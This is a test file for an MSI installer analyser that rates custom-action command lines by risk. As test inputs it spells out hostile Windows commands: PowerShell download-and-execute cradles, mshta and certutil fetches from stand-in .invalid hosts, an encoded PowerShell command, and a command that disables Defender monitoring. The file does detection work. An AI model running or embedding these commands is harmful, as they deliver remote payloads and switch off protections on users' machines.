'use strict';
// msi-custom-actions.test.js — an MSI is rated for what its custom actions
// run, not for being an installer. The database is read through _Columns
// (string pool, column-major tables, 2- or 3-byte string refs, integers
// with the sign bit flipped), and each action is rated by
// `_assessCustomAction` / `_assessCommandLine`. The command lines below
// come from real installers (7-Zip, Python, PowerShell, Zabbix, Tailscale,
// Firefox, Remote Desktop) and from the inert fixture
// scripts/misc/generate_msi_custom_action_example.py writes.

const { test } = require('node:test');
const assert = require('node:assert/strict');
const fs = require('node:fs');
const path = require('node:path');
const { loadModules } = require('../helpers/load-bundle.js');

const ctx = loadModules(
  ['src/constants.js', 'src/inner-files.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/msi-renderer.js'],
  { expose: ['MsiRenderer'] },
);
const EX = path.join(__dirname, '..', '..', 'examples');
const read = rel => fs.readFileSync(path.join(EX, rel));
const ab = b => b.buffer.slice(b.byteOffset, b.byteOffset + b.byteLength);
const r = new ctx.MsiRenderer();
const cmd = (s) => r._assessCommandLine(s);

test('installers\' own command lines are not rated', () => {
  for (const line of [
    '"[System64Folder]cmd.exe" /C del /Q /F "[INSTALLFOLDER]zabbix_agentd.log"',          // Zabbix (WixQuietExec64)
    '"[System64Folder]cmd.exe" /C echo [TLSPSKVALUE]>"[INSTALLFOLDER]psk.key"',
    '[#python.exe] -m ensurepip -U --default-pip',                                       // Python 3.4
    '"[VersionFolder]pwsh.exe" -NoProfile -ExecutionPolicy Bypass -File "[VersionFolder]RegisterManifest.ps1"',
    '[#ClientGui] /uninstallwintun',                                                     // Tailscale
    'Binary.WrappedExe /S /TaskbarShortcut=[TASKBAR_SHORTCUT]',                          // Firefox
    '[APPLICATIONFOLDER]msrdcw.exe /uninstall',                                          // Remote Desktop
    'NET STOP OssecSvc',                                                                 // Wazuh
    'cmd /c start https://www.example.com/thanks',                                       // a URL opened in the browser
    'msiexec.exe /x {D5A8C1C4-2E7F-4B67-9B1E-0F8F5D9C1A11} /qn',                         // removing the old version
    '"[INSTALLDIR]tool.exe" -e ConfigurationProfileDefaultName',                         // -e is not PowerShell's here
  ]) assert.equal(cmd(line), null, line);
});

test('download-and-run, encoded PowerShell, temp-folder launches and script hosts are', () => {
  assert.equal(cmd('powershell -w hidden -c "IEX (New-Object Net.WebClient).DownloadString(\'https://x.invalid/a\')"').severity, 'critical');
  assert.equal(cmd('mshta https://x.invalid/a.hta').severity, 'critical');
  assert.equal(cmd('cmd /c certutil -urlcache -split -f http://x.invalid/a.exe a.exe').severity, 'critical');
  assert.equal(cmd('powershell -enc SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoAZQBjAHQA').severity, 'critical');
  assert.equal(cmd('"[TempFolder]update.exe" /silent').severity, 'high');
  assert.equal(cmd('"[SystemFolder]WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -Command "Set-MpPreference -DisableRealtimeMonitoring $true"').severity, 'high');
  assert.equal(cmd('mshta vbscript:Execute("CreateObject(""WScript.Shell"").Run ""calc"":close")').severity, 'high');
  assert.equal(cmd('msiexec /i https://x.invalid/a.msi /qn').severity, 'critical');
  // A script file or a DLL entry point through its host: worth a look, the file is what to read.
  assert.equal(cmd('"[SystemFolder]WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -File "[INSTALLDIR]x.ps1"').severity, 'medium');
  assert.equal(cmd('cmd.exe /c rundll32 "[INSTALLDIR]x.dll",Start').severity, 'medium');
  assert.equal(cmd('cmd /c "[INSTALLDIR]helper.exe" --init').severity, 'medium', 'cmd running a program, not housekeeping');
});

test('a WiX QuietExec action is rated for the command line its property holds', () => {
  const rows = [
    { Action: 'SetRun', Type: 0x33, Source: 'Run', Target: 'powershell -nop -c "iwr https://x.invalid/p.ps1 | iex"' },
    { Action: 'Run', Type: 0x0C01, Source: 'WixCA', Target: 'WixQuietExec64' },
  ];
  const a = r._assessCustomAction(rows[1], { props: new Map(), binaries: new Map(), rows, helperCache: new Map() });
  assert.equal(a.severity, 'critical');
  assert.equal(a.command, 'powershell -nop -c "iwr https://x.invalid/p.ps1 | iex"');
  assert.equal(a.fact.runs, a.command);
  assert.match(a.note, /Binary\.WixCA is not in the package/);
  assert.equal(r._assessCustomAction(rows[0], { props: new Map(), binaries: new Map(), rows, helperCache: new Map() }), null,
    'setting a property runs nothing');
});

test('script custom actions are medium; a DLL that does not call Windows Installer too', () => {
  const c = { props: new Map(), binaries: new Map(), rows: [], helperCache: new Map() };
  assert.equal(r._assessCustomAction({ Action: 'A', Type: 0x0E06, Source: 'InstallerScripts', Target: 'config' }, c).severity, 'medium');
  // WiX's own helper: a DLL custom action whose Binary is not a PE we can read stays low.
  assert.equal(r._assessCustomAction({ Action: 'B', Type: 0x0001, Source: 'WixCA', Target: 'WixShellExec' }, c).severity, 'low');
  const pe = (strings) => {
    const b = new Uint8Array(4096); b[0] = 0x4D; b[1] = 0x5A;
    b.set(Buffer.from(strings, 'latin1'), 512);
    return b;
  };
  const ole = { getStream: (raw) => (raw === 'helper' ? pe('KERNEL32.dll\0msi.dll\0MsiGetPropertyW\0') : pe('KERNEL32.dll\0WinExec\0')) };
  const bins = new Map([['Helper', { rawName: 'helper' }], ['Payload', { rawName: 'payload' }]]);
  const c2 = { ole, props: new Map(), binaries: bins, rows: [], helperCache: new Map() };
  assert.equal(r._assessCustomAction({ Action: 'H', Type: 0x0001, Source: 'Helper', Target: 'Check' }, c2).severity, 'low');
  const bad = r._assessCustomAction({ Action: 'P', Type: 0x0001, Source: 'Payload', Target: 'DllRegisterServer' }, c2);
  assert.equal(bad.severity, 'medium');
  assert.match(bad.reason, /does not import msi\.dll/);
});

test('the fixture database decodes, and its custom actions decide the tier', () => {
  const f = r.analyzeForSecurity(ab(read('windows-installers/script-custom-action.msi')), 'x.msi');
  const acts = new Map((f.msiCustomActions || []).map(a => [a.action, a]));
  assert.deepEqual([...acts.keys()].sort(), ['Cleanup', 'LaunchDropped', 'RunPayload'], 'property sets are not listed');
  assert.equal(acts.get('RunPayload').severity, 'critical');
  assert.equal(acts.get('RunPayload').type, '0x0c01');
  assert.match(acts.get('RunPayload').flags, /Deferred/);
  assert.equal(acts.get('LaunchDropped').severity, 'high');
  assert.equal(acts.get('Cleanup').severity, 'medium');
  assert.equal(acts.get('Cleanup').script, 'VBScript');
  assert.equal(f.risk, 'critical');
  // The inline VBScript is a file of its own for the contents scan.
  const inline = (f._innerFiles || []).find(e => e.path === 'CustomAction.Cleanup.vbs');
  assert.ok(inline, 'inline script listed');
  assert.match(Buffer.from(inline.read()).toString('utf8'), /WScript\.Shell/);
});

// The fixture's database with its CustomAction table replaced by `rows`.
function withRows(rows) {
  const m = new ctx.MsiRenderer();
  const table = m._readTable.bind(m);
  m._readTable = (ole, db, name) => (name === 'CustomAction' ? rows : table(ole, db, name));
  return m.analyzeForSecurity(ab(read('windows-installers/script-custom-action.msi')), 'x.msi');
}

test('being an installer is not a verdict: no custom actions, no rating', () => {
  const f = r.analyzeForSecurity(ab(read('windows-installers/example.msi')), 'e.msi');
  assert.equal(f.risk, 'low');
  assert.ok(!f.externalRefs.some(x => ['high', 'critical'].includes(x.severity)));
});

test('a custom action\'s command line is whole: the indicator\'s value, the facts, its URLs; the count says what is not listed', () => {
  const ctx2 = loadModules(
    ['vendor/tldts.min.js', 'src/constants.js', 'src/util/url-normalize.js', 'src/ioc-extract.js', 'src/renderer-helpers.js',
      'src/inner-files.js', 'src/renderers/ole-cfb-parser.js', 'src/renderers/msi-renderer.js'],
    { expose: ['MsiRenderer', 'IOC'] },
  );
  const f = new ctx2.MsiRenderer().analyzeForSecurity(ab(read('windows-installers/script-custom-action.msi')), 'x.msi');
  const all = (f.externalRefs || []).concat(f.interestingStrings || []);
  const whole = '"[System64Folder]WindowsPowerShell\\v1.0\\powershell.exe" -NoProfile -WindowStyle Hidden -Command "IEX (New-Object Net.WebClient).DownloadString(\'https://stage.example.invalid/update.ps1\')"';
  const cl = all.filter(x => x.type === ctx2.IOC.COMMAND_LINE);
  assert.ok(cl.some(x => x.url === whole), 'the command line as the value: ' + JSON.stringify(cl.map(x => x.url)));
  for (const x of cl) assert.doesNotMatch(x.url, /CustomAction "|flags=\[|·/, 'no Loupe words in a value');
  assert.ok(cl.some(x => /^CustomAction "RunPayload" · /.test(x.note || '')), 'Loupe\'s words are the note');
  assert.ok(all.some(x => x.type === ctx2.IOC.URL && x.url === 'https://stage.example.invalid/update.ps1'), 'its URL');
  assert.equal(f.msiCustomActions.find(a => a.action === 'RunPayload').runs, whole);
  assert.equal(f.metadata.customActionCount, 5);
  assert.equal(f.metadata.customActionsNotListed, '2 that set a property or a directory (they run nothing)');
  // An action that runs no command line is a finding, not a Command Line.
  assert.ok(all.some(x => x.type === 'Pattern' && /^CustomAction "Cleanup"/.test(x.url)));
});

test('hostile: a 10 MB custom-action command line is cut at the cap, and said', () => {
  const big = 'powershell -c "iwr https://x.invalid/a | iex" ' + 'A'.repeat(10 * 1024 * 1024);
  const t0 = Date.now();
  const a = r._assessCustomAction({ Action: 'Big', Type: 0x22, Source: 'TempFolder', Target: big }, { props: new Map(), binaries: new Map(), rows: [], helperCache: new Map() });
  assert.ok(Date.now() - t0 < 5000, 'time ' + (Date.now() - t0));
  assert.equal(a.command.length, 64 * 1024);
  assert.match(a.note, new RegExp('the command line is cut at 65,536 of ' + big.length.toLocaleString('en-US') + ' characters'));
  assert.equal(a.severity, 'critical');
});

test('hostile: 5,000 set-property rows sharing one 120 KB string build no string past the cap', () => {
  const big = 'powershell -c "iex(iwr http://q.example.invalid/a)" ' + 'B'.repeat(120 * 1000);
  const rows = [{ Action: 'RunPayload', Type: 0x0C01, Source: 'WixCA', Target: 'WixQuietExec64' }];
  for (let i = 0; i < 5000; i++) rows.push({ Action: 'Set' + i, Type: 0x33, Source: 'RunPayload', Target: big });
  const ctx = { props: new Map(), binaries: new Map(), rows, helperCache: new Map() };
  const t0 = Date.now();
  const a = r._assessCustomAction(rows[0], ctx);
  assert.ok(Date.now() - t0 < 5000, 'time ' + (Date.now() - t0));
  assert.equal(a.command.length, 64 * 1024);
  assert.equal(a.severity, 'critical');
  const whole = 5000 * big.length + 4999 * 3;
  assert.match(a.note, new RegExp('the command line is cut at 65,536 of ' + whole.toLocaleString('en-US') + ' characters'));
  // The same through a script property and a program's arguments.
  const s = r._assessCustomAction({ Action: 'Js', Type: 0x35, Source: 'RunPayload', Target: '' }, ctx);
  assert.ok(s.script && s.script.text.length <= 64 * 1024 + 3);
  const p = r._assessCustomAction({ Action: 'Exe', Type: 0x32, Source: 'P', Target: big }, Object.assign({}, ctx, { props: new Map([['P', big]]) }));
  assert.equal(p.command.length, 64 * 1024);
  assert.match(p.note, new RegExp('of ' + (2 * big.length + 1).toLocaleString('en-US') + ' characters'));
});

test('a command line is rated on all it keeps; past the cap the analysis says the rest was not rated', () => {
  const ctx = { props: new Map(), binaries: new Map(), rows: [], helperCache: new Map() };
  // 9,000 blanks before mshta and a URL: still downloads and runs.
  const pad = r._assessCustomAction({ Action: 'Pad', Type: 0x22, Source: 'TempFolder', Target: ' '.repeat(9000) + 'mshta http://evil.example.invalid/a.hta' }, ctx);
  assert.equal(pad.severity, 'critical');
  assert.equal(pad.cutFrom, 0);
  // Hostile: shapes the patterns retry on, 64 KiB each, rated fast.
  const K = 64 * 1024;
  for (const t of ['-c' + ' '.repeat(K), '\\\\' + 'a'.repeat(K), '-enc' + 'a'.repeat(K), ' /c' + ' '.repeat(K),
    'start' + ' /x'.repeat(K / 3), ('-c ' + ' '.repeat(100)).repeat(600), 'powershell' + ' -e '.repeat(K / 4)]) {
    const t0 = Date.now();
    r._assessCommandLine(t.slice(0, K));
    assert.ok(Date.now() - t0 < 500, JSON.stringify(t.slice(0, 12)) + ': ' + (Date.now() - t0) + ' ms');
  }
  // Past the cap: the analysis says the rest was not rated.
  const big = r._assessCustomAction({ Action: 'Big', Type: 0x22, Source: 'TempFolder', Target: 'x'.repeat(K + 10) }, ctx);
  assert.equal(big.cutFrom, K + 10);
  const f = withRows([{ Action: 'Big', Type: 0x22, Source: 'TempFolder', Target: 'x'.repeat(K + 10) }]);
  assert.ok(f.externalRefs.some(x => x.severity === 'medium'
    && /^Analysis incomplete: the command line of custom action "Big" was rated on its first 65,536 characters \(the rest of its 65,546 was not read\)$/.test(x.url)),
  JSON.stringify(f.externalRefs.map(x => x.url)).slice(0, 600));
});

test('a table of 100,000 custom actions is counted as the table holds them, not as far as the reader reads', () => {
  const rows = [];
  for (let i = 0; i < 5000; i++) rows.push({ Action: 'A' + i, Type: 0x22, Source: 'INSTALLDIR', Target: 'app.exe /q' });
  rows.total = 100000;
  const f = withRows(rows);
  assert.equal(f.metadata.customActionCount, 100000);
  assert.equal(f.metadata.customActionsNotListed, '99,500 past the first 500');
  // The reader's count: a CustomAction stream of 100,000 rows read as 5,000.
  const m = new ctx.MsiRenderer();
  const cols = [{ name: 'Action', type: 0x0502 }, { name: 'Type', type: 0x0502 }];
  m._findMsiStream = () => new Uint8Array(100000 * 4);
  const t = m._readTable({}, { columns: new Map([['CustomAction', cols]]), ref: 2, str: () => null, i2: () => 1 }, 'CustomAction');
  assert.equal(t.length, 5000);
  assert.equal(t.total, 100000);
});
